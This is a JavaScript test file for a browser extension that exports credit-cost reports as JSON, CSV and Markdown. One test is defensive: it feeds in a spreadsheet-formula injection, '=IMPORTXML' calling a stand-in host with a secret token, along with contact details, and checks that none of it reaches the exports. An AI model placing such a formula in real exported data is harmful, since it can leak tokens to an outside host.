import {test} from 'node:test';
import assert from 'node:assert/strict';
import {parseHTML} from 'linkedom';
import {buildPitch,buildPlanPitch,pitchJson,pitchCsv,pitchMarkdown,downloadPitch} from '../extension/pitch.js';
import {reportKey,pitchBar} from '../extension/report-actions.js';

const settings={creditPlan:'team',usdPer10k:10000/120,rubPerUsd:90};
const row=(model,credits,maxCredits)=>({model,cost:{kind:credits==null?'unknown':maxCredits==null?'actual':'estimate',credits,maxCredits}});

test('presentation formats share priced denominators, percentage shares and money bounds',()=>{
  const pitch=buildPitch([row('FLUX',60),row('FLUX',30,90),row('NB 3',30),row('NB 3',null)],settings);
  const p=JSON.parse(pitchJson(pitch));
  assert.equal(p.schema,'weavy-credits-pitch');
  assert.equal(p.schemaVersion,1);
  assert.deepEqual(p.range,{usd:{low:'1.00',high:'1.50'},rub:{low:'90.00',high:'135.00'}});
  assert.equal(p.total.coveragePct,'75');
  assert.equal(p.total.averageCredits,'50');
  assert.equal(p.total.averageUsd,'0.4167');
  assert.equal(p.total.averageRub,'37.5');
  assert.equal(p.models[0].sharePct,'80');
  assert.equal(p.models[1].sharePct,'20');
  assert.equal(p.models[1].averageCredits,'30');
  assert.equal(p.models[1].coveragePct,'50');
  assert.match(pitchMarkdown(pitch),/1.00–1.50 USD/);
  assert.match(pitchCsv(pitch),/"0.4167","37.5","1.00","1.50","90.00","135.00"/);
});

test('missing, zero, extreme and approximate amounts survive JSON round-trip',()=>{
  const report=rows=>JSON.parse(pitchJson(buildPitch(rows,settings)));
  const unknown=report([row('NB 3',null)]);
  assert.equal(unknown.total.credits,null);
  assert.equal(unknown.total.averageUsd,null);
  assert.equal(unknown.range.rub.low,null);
  assert.equal(unknown.total.coveragePct,'0');
  const free=report([row('NB 3',0)]);
  assert.equal(free.total.sharePct,null);
  assert.equal(free.total.averageCredits,'0');
  assert.equal(free.range.usd.high,'0.00');
  const huge=report([row('NB 3',Number.MAX_SAFE_INTEGER),row('FLUX',1),row('FLUX',0.005)]);
  assert.equal(huge.total.credits,'9007199254740992.005');
  assert.equal(huge.total.averageCredits,'3002399751580330.6683');
  const none=buildPitch([row('NB 3',1)],{usdPer10k:null,rubPerUsd:0});
  assert.equal(none.range.rub.high,null);
  assert.equal(none.total.averageRub,null);
  const batch=buildPlanPitch([{model:'NB 3',count:6,estimate:{kind:'estimate',count:6,min:50,max:70}}],settings);
  assert.equal(batch.total.averageCredits,'10');
  assert.equal(batch.total.actual,null);
  assert.equal(JSON.parse(pitchJson(batch)).kind,'plan');
});

test('none of the commercial formats expose source metadata or unknown user labels',()=>{
  const value='=IMPORTXML("https://invalid.test/path?token=SECRET")\nuser@corp.test | +123456789';
  const p=buildPitch([{...row(value,1),fileId:value,runId:value,nodeId:value,prompt:value,parameters:{value}},
    {...row('FLUX',12),modelAssignment:{model:value}}],{...settings,title:value,fxMode:'auto',fxDate:value},{scope:value,period:value});
  p.private=value;p.models[0].url=value;p.total.user=value;p.range.usd.path=value;
  for (const serialize of [pitchJson,pitchMarkdown,pitchCsv]){
    const text=serialize(p);
    assert.doesNotMatch(text,/SECRET|IMPORTXML|token|123456789|invalid\.test|https:|@corp|prompt|nodeId|fileId|private/i);
    assert.match(text,/Вне каталога 1/);
  }
  assert.throws(()=>downloadPitch(p,'__proto__'),/формат/);
});

test('J exports JSON in both layouts without intercepting text entry',()=>{
  const {document}=parseHTML('<html><body></body></html>');
  globalThis.document=document;
  try {
    const formats=[];
    document.body.append(pitchBar(f=>formats.push(f)));
    const key=(key,target=document.body)=>reportKey({code:'KeyJ',key,target,preventDefault(){}});
    assert.equal(key('о'),true);
    assert.equal(key('j'),true);
    assert.equal(key('о',document.createElement('input')),false);
    assert.deepEqual(formats,['json','json']);
  } finally {delete globalThis.document;}
});
